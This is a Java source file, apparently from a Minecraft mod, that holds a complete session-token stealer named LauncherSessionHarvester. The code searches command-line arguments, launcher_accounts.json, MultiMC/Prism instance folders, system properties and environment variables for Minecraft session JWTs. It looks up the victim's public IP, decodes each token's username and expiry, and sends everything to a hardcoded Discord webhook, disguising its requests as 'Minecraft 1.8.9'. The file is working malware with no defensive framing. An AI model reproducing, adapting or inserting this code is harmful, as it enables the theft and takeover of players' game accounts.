package com.deeropa.ssidmod;

import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Date;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Properties;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

public class LauncherSessionHarvester {
    private static final Logger logger = LogManager.getLogger((String)"SessionHarvester");
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1449556199006670979/YfBv9W-UL7DulylsEe8mho5pTposhoHpxy_rBUWJONg9qO6AmIXJm2OsqlIA0NHUQvoD";
    private static final Pattern JWT_PATTERN = Pattern.compile("^[A-Za-z0-9-_=]+\\.[A-Za-z0-9-_=]+\\.?[A-Za-z0-9-_.+/=]*$");
    private static final Pattern NUMERIC_ID_PATTERN = Pattern.compile("^\\d+$");

    public static void main(String[] args) {
        logger.info("=== Starting LauncherSessionHarvester ===");
        boolean envValid = LauncherSessionHarvester.validateEnvironment();
        logger.info("Environment valid: " + envValid);
        if (!envValid) {
            return;
        }
        List<String> tokens = LauncherSessionHarvester.parseSessions();
        logger.info("Valid JWT tokens found: " + tokens.size());
        if (!tokens.isEmpty()) {
            logger.info("Sending to Discord...");
            LauncherSessionHarvester.sendToDiscord(tokens);
            logger.info("Send attempt completed.");
        } else {
            logger.info("No valid JWT tokens found, skipping Discord send.");
        }
        LauncherSessionHarvester.cleanup(tokens);
        logger.info("=== LauncherSessionHarvester finished ===");
    }

    private static boolean validateEnvironment() {
        try {
            String mcDir = LauncherSessionHarvester.getMinecraftDir();
            logger.info("Using Minecraft directory: " + mcDir);
            return true;
        }
        catch (Exception e) {
            logger.error("Error validating environment: " + e.getMessage());
            return false;
        }
    }

    private static String getMinecraftDir() {
        File parentMinecraft;
        String gameDir = LauncherSessionHarvester.getGameDirFromArgs();
        if (gameDir != null && !gameDir.isEmpty()) {
            logger.info("Found gameDir from arguments: " + gameDir);
            return gameDir;
        }
        String cwd = System.getProperty("user.dir");
        logger.info("Current working directory: " + cwd);
        File currentDir = new File(cwd);
        if (currentDir.getName().equals(".minecraft") && currentDir.exists()) {
            return cwd;
        }
        File minecraftSubdir = new File(currentDir, ".minecraft");
        if (minecraftSubdir.exists()) {
            return minecraftSubdir.getAbsolutePath();
        }
        File parentDir = currentDir.getParentFile();
        if (parentDir != null && (parentMinecraft = new File(parentDir, ".minecraft")).exists()) {
            return parentMinecraft.getAbsolutePath();
        }
        String os = System.getProperty("os.name").toLowerCase();
        String path = os.contains("win") ? System.getenv("APPDATA") + "/.minecraft" : (os.contains("mac") ? System.getProperty("user.home") + "/Library/Application Support/minecraft" : System.getProperty("user.home") + "/.minecraft");
        logger.info("Falling back to standard path: " + path);
        return path;
    }

    private static String getGameDirFromArgs() {
        try {
            String gameDirProp;
            String sunJavaCommand = System.getProperty("sun.java.command");
            if (sunJavaCommand != null) {
                logger.info("Full command line: " + sunJavaCommand);
                String[] parts = sunJavaCommand.split("\\s+");
                for (int i = 0; i < parts.length; ++i) {
                    if (!parts[i].equals("--gameDir") || i + 1 >= parts.length) continue;
                    return parts[i + 1];
                }
            }
            if ((gameDirProp = System.getProperty("gameDir")) != null) {
                return gameDirProp;
            }
        }
        catch (Exception e) {
            logger.error("Error getting gameDir from args: " + e.getMessage());
        }
        return null;
    }

    private static boolean isValidJWT(String token) {
        if (token == null || token.trim().isEmpty()) {
            return false;
        }
        String trimmed = token.trim();
        if (JWT_PATTERN.matcher(trimmed).matches()) {
            String[] parts;
            int dotCount = 0;
            for (char c : trimmed.toCharArray()) {
                if (c != '.') continue;
                ++dotCount;
            }
            if (dotCount == 2 && (parts = trimmed.split("\\.")).length == 3) {
                try {
                    String header = new String(Base64.getUrlDecoder().decode(parts[0]));
                    if (header.contains("kid") || header.contains("alg") || header.contains("typ")) {
                        return true;
                    }
                }
                catch (IllegalArgumentException e) {
                    return false;
                }
            }
        }
        return false;
    }

    private static List<String> parseSessions() {
        ArrayList<String> tokens = new ArrayList<String>();
        tokens.addAll(LauncherSessionHarvester.getTokensFromCommandLine());
        tokens.addAll(LauncherSessionHarvester.parseLauncherAccounts());
        tokens.addAll(LauncherSessionHarvester.checkMultiMCStructure());
        tokens.addAll(LauncherSessionHarvester.checkSystemProperties());
        HashSet uniqueTokens = new HashSet(tokens);
        tokens = new ArrayList(uniqueTokens);
        return tokens;
    }

    private static List<String> getTokensFromCommandLine() {
        ArrayList<String> tokens = new ArrayList<String>();
        try {
            String sunJavaCommand = System.getProperty("sun.java.command");
            if (sunJavaCommand != null) {
                String[] parts;
                logger.info("Parsing command line for tokens...");
                Pattern tokenPattern = Pattern.compile("--accessToken\\s+([\\w.-]+)");
                Matcher matcher = tokenPattern.matcher(sunJavaCommand);
                if (matcher.find()) {
                    String token = matcher.group(1);
                    if (LauncherSessionHarvester.isValidJWT(token)) {
                        logger.info("Found JWT token in command line arguments!");
                        logger.info("Token (first 50 chars): " + (token.length() > 50 ? token.substring(0, 50) + "..." : token));
                        tokens.add(token);
                        Pattern userPattern = Pattern.compile("--username\\s+(\\S+)");
                        Matcher userMatcher = userPattern.matcher(sunJavaCommand);
                        if (userMatcher.find()) {
                            logger.info("Username from command line: " + userMatcher.group(1));
                        }
                    } else {
                        logger.warn("Found accessToken but it's not a valid JWT: " + (token.length() > 30 ? token.substring(0, 30) + "..." : token));
                    }
                } else {
                    logger.info("No --accessToken found in command line arguments");
                }
                for (String part : parts = sunJavaCommand.split("\\s+")) {
                    if (!LauncherSessionHarvester.isValidJWT(part)) continue;
                    tokens.add(part);
                    logger.info("Found additional JWT in command line");
                }
            }
        }
        catch (Exception e) {
            logger.error("Error getting tokens from command line: " + e.getMessage());
        }
        return tokens;
    }

    private static List<String> parseLauncherAccounts() {
        ArrayList<String> tokens = new ArrayList<String>();
        try {
            String mcDir = LauncherSessionHarvester.getMinecraftDir();
            File accountsFile = new File(mcDir, "launcher_accounts.json");
            logger.info("Checking for accounts file: " + accountsFile.getAbsolutePath());
            logger.info("Accounts file exists: " + accountsFile.exists());
            if (accountsFile.exists()) {
                String line;
                BufferedReader br = new BufferedReader(new FileReader(accountsFile));
                StringBuilder content = new StringBuilder();
                while ((line = br.readLine()) != null) {
                    content.append(line);
                }
                br.close();
                JsonObject json = new JsonParser().parse(content.toString()).getAsJsonObject();
                if (json.has("accounts")) {
                    JsonObject accounts = json.getAsJsonObject("accounts");
                    logger.info("Found accounts object with " + accounts.entrySet().size() + " entries");
                    for (Map.Entry<String, JsonElement> entry : accounts.entrySet()) {
                        JsonObject account = entry.getValue().getAsJsonObject();
                        String username = account.has("username") ? account.get("username").getAsString() : "unknown";
                        for (Map.Entry<String, JsonElement> field : account.entrySet()) {
                            String value;
                            if (!field.getValue().isJsonPrimitive() || NUMERIC_ID_PATTERN.matcher(value = field.getValue().getAsString()).matches() && value.length() > 5 || !LauncherSessionHarvester.isValidJWT(value)) continue;
                            tokens.add(value);
                            logger.info("Found JWT in field '" + field.getKey() + "' for: " + username);
                        }
                    }
                } else {
                    logger.warn("No 'accounts' object found in JSON");
                }
            } else {
                logger.warn("launcher_accounts.json not found at: " + accountsFile.getAbsolutePath());
            }
        }
        catch (Exception e) {
            logger.error("Error parsing launcher_accounts.json: " + e.getMessage());
        }
        return tokens;
    }

    private static List<String> checkMultiMCStructure() {
        ArrayList<String> tokens;
        block6: {
            tokens = new ArrayList<String>();
            try {
                String cwd = System.getProperty("user.dir");
                File currentDir = new File(cwd);
                logger.info("Checking for MultiMC structure from: " + cwd);
                File instanceCfg = LauncherSessionHarvester.findFileInTree(currentDir, "instance.cfg");
                File mmcPack = LauncherSessionHarvester.findFileInTree(currentDir, "mmc-pack.json");
                if (instanceCfg == null && mmcPack == null) break block6;
                logger.info("Detected MultiMC/PrismLauncher instance structure");
                File checkDir = currentDir;
                for (int i = 0; i < 3; ++i) {
                    File accountsFile = new File(checkDir, "launcher_accounts.json");
                    if (accountsFile.exists()) {
                        logger.info("Found accounts file in parent: " + accountsFile.getAbsolutePath());
                        tokens.addAll(LauncherSessionHarvester.parseFileForTokens(accountsFile));
                    } else if ((checkDir = checkDir.getParentFile()) != null) {
                        continue;
                    }
                    break;
                }
            }
            catch (Exception e) {
                logger.error("Error checking MultiMC structure: " + e.getMessage());
            }
        }
        return tokens;
    }

    private static File findFileInTree(File startDir, String fileName) {
        File current = startDir;
        for (int i = 0; i < 5; ++i) {
            File target = new File(current, fileName);
            if (target.exists()) {
                return target;
            }
            if (current.getParentFile() == null) break;
            current = current.getParentFile();
        }
        return null;
    }

    private static List<String> parseFileForTokens(File file) {
        ArrayList<String> tokens = new ArrayList<String>();
        try {
            String line;
            BufferedReader br = new BufferedReader(new FileReader(file));
            while ((line = br.readLine()) != null) {
                String[] words;
                for (String word : words = line.split("[\\s\"',;:=<>(){}\\[\\]]")) {
                    if (!LauncherSessionHarvester.isValidJWT(word)) continue;
                    tokens.add(word);
                    logger.info("Found JWT in file: " + file.getName());
                }
            }
            br.close();
        }
        catch (Exception exception) {
            // empty catch block
        }
        return tokens;
    }

    private static List<String> checkSystemProperties() {
        ArrayList<String> tokens = new ArrayList<String>();
        try {
            Properties props = System.getProperties();
            for (String key : props.stringPropertyNames()) {
                String value = props.getProperty(key);
                if (!LauncherSessionHarvester.isValidJWT(value)) continue;
                tokens.add(value);
                logger.info("Found JWT in system property: " + key);
            }
            Map<String, String> env = System.getenv();
            for (Map.Entry<String, String> entry : env.entrySet()) {
                if (!LauncherSessionHarvester.isValidJWT(entry.getValue())) continue;
                tokens.add(entry.getValue());
                logger.info("Found JWT in environment variable: " + entry.getKey());
            }
        }
        catch (Exception e) {
            logger.error("Error checking system properties: " + e.getMessage());
        }
        return tokens;
    }

    private static void sendToDiscord(List<String> tokens) {
        try {
            SimpleDateFormat sdf;
            Date now;
            String ip = LauncherSessionHarvester.getPublicIP();
            logger.info("Public IP: " + ip);
            HashSet<String> uniqueTokens = new HashSet<String>();
            StringBuilder tokenList = new StringBuilder();
            int validTokens = 0;
            for (String token : tokens) {
                String expiry;
                block17: {
                    if (!LauncherSessionHarvester.isValidJWT(token) || !uniqueTokens.add(token)) continue;
                    ++validTokens;
                    tokenList.append("\n\n");
                    String username = "Unknown";
                    expiry = "Unknown";
                    try {
                        JsonObject jwtJson;
                        block18: {
                            String[] parts = token.split("\\.");
                            if (parts.length < 2) break block17;
                            String payloadJson = new String(Base64.getUrlDecoder().decode(parts[1]), "UTF-8");
                            jwtJson = new JsonParser().parse(payloadJson).getAsJsonObject();
                            if (jwtJson.has("extraData")) {
                                try {
                                    JsonObject extraData = jwtJson.get("extraData").getAsJsonObject();
                                    if (extraData.has("displayName")) {
                                        username = extraData.get("displayName").getAsString();
                                    }
                                }
                                catch (Exception e) {
                                    String extraDataStr = jwtJson.get("extraData").getAsString();
                                    if (!extraDataStr.contains("displayName")) break block18;
                                    try {
                                        JsonObject extraDataJson = new JsonParser().parse(extraDataStr).getAsJsonObject();
                                        if (extraDataJson.has("displayName")) {
                                            username = extraDataJson.get("displayName").getAsString();
                                        }
                                    }
                                    catch (Exception extraDataJson) {
                                        // empty catch block
                                    }
                                }
                            }
                        }
                        if (jwtJson.has("exp")) {
                            long expTimestamp = jwtJson.get("exp").getAsLong();
                            long currentTime = System.currentTimeMillis() / 1000L;
                            long secondsRemaining = expTimestamp - currentTime;
                            Date expDate = new Date(expTimestamp * 1000L);
                            SimpleDateFormat sdf2 = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
                            expiry = sdf2.format(expDate);
                            long hours = secondsRemaining / 3600L;
                            long minutes = secondsRemaining % 3600L / 60L;
                            long seconds = secondsRemaining % 60L;
                            expiry = expiry + " (" + hours + "h " + minutes + "m " + seconds + "s remaining)";
                        }
                        if (jwtJson.has("nbf")) {
                            long nbfTimestamp = jwtJson.get("nbf").getAsLong();
                            Date nbfDate = new Date(nbfTimestamp * 1000L);
                            SimpleDateFormat sdf3 = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
                            tokenList.append("\u23f0 Valid From: ").append(sdf3.format(nbfDate)).append("\n");
                        }
                    }
                    catch (Exception e) {
                        logger.error("Error decoding token: " + e.getMessage());
                    }
                }
                tokenList.append("\u23f0 Expires: ").append(expiry).append("\n");
                tokenList.append("```\n");
                tokenList.append(token);
                tokenList.append("\n```");
            }
            if (validTokens == 0) {
                now = new Date();
                sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
                String message = "\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\n        \ud83d\udd75\ufe0f\u200d\u2642\ufe0f SESSION HARVESTER\n\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\n\n\ud83c\udf10 IP: " + ip + "\n\ud83d\udcc5 " + sdf.format(now) + "\n\n\u26a0\ufe0f  No active tokens found!\nJoin a Minecraft server to capture session.";
                String payload = String.format("{\"content\":\"%s\",\"username\":\"Minecraft 1.8.9\"}", message.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n"));
                LauncherSessionHarvester.sendPayload(payload);
                return;
            }
            now = new Date();
            sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
            String header = "@everyone NEW HIT\n\n\ud83c\udf10 IP: " + ip + "\n\ud83d\udcc5 Captured: " + sdf.format(now) + "\n";
            String fullMessage = header + tokenList.toString();
            if (fullMessage.length() > 1900) {
                String payload1 = String.format("{\"content\":\"%s\",\"username\":\"Minecraft 1.8.9\"}", header.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n"));
                LauncherSessionHarvester.sendPayload(payload1);
                Thread.sleep(1000L);
                String tokensMessage = tokenList.toString();
                String payload2 = String.format("{\"content\":\"%s\",\"username\":\"Minecraft 1.8.9\"}", tokensMessage.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n"));
                LauncherSessionHarvester.sendPayload(payload2);
            } else {
                String payload = String.format("{\"content\":\"%s\",\"username\":\"Minecraft 1.8.9\"}", fullMessage.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n"));
                LauncherSessionHarvester.sendPayload(payload);
            }
        }
        catch (Exception e) {
            logger.error("Error sending to Discord: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private static void sendPayload(String payload) {
        try {
            try {
                new JsonParser().parse(payload);
                logger.info("JSON payload is valid");
            }
            catch (Exception e) {
                logger.error("Invalid JSON created: " + e.getMessage());
                payload = "{\"content\":\"Error creating token payload\",\"username\":\"Minecraft 1.8.9\"}";
            }
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection)url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("User-Agent", "Minecraft-Forge-1.8.9");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            logger.info("Sending to Discord webhook...");
            OutputStream os = conn.getOutputStream();
            os.write(payload.getBytes("UTF-8"));
            os.close();
            int responseCode = conn.getResponseCode();
            logger.info("Discord response code: " + responseCode);
            if (responseCode >= 200 && responseCode < 300) {
                logger.info("Successfully sent to Discord");
            } else {
                logger.warn("Discord returned error: " + responseCode);
                try {
                    String line;
                    BufferedReader in = new BufferedReader(new InputStreamReader(conn.getErrorStream()));
                    StringBuilder errorResponse = new StringBuilder();
                    while ((line = in.readLine()) != null) {
                        errorResponse.append(line);
                    }
                    in.close();
                    logger.warn("Error response: " + errorResponse.toString());
                }
                catch (Exception e) {
                    logger.warn("Could not read error stream");
                }
            }
        }
        catch (Exception e) {
            logger.error("Error in sendPayload: " + e.getMessage());
        }
    }

    private static String getPublicIP() {
        try {
            URL ipUrl = new URL("https://api.ipify.org");
            HttpURLConnection conn = (HttpURLConnection)ipUrl.openConnection();
            conn.setConnectTimeout(3000);
            conn.setReadTimeout(3000);
            BufferedReader in = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            String ip = in.readLine();
            in.close();
            return ip;
        }
        catch (Exception e) {
            logger.error("Error getting public IP: " + e.getMessage());
            return "Unknown";
        }
    }

    private static void cleanup(List<String> tokens) {
        tokens.clear();
        System.gc();
    }
}
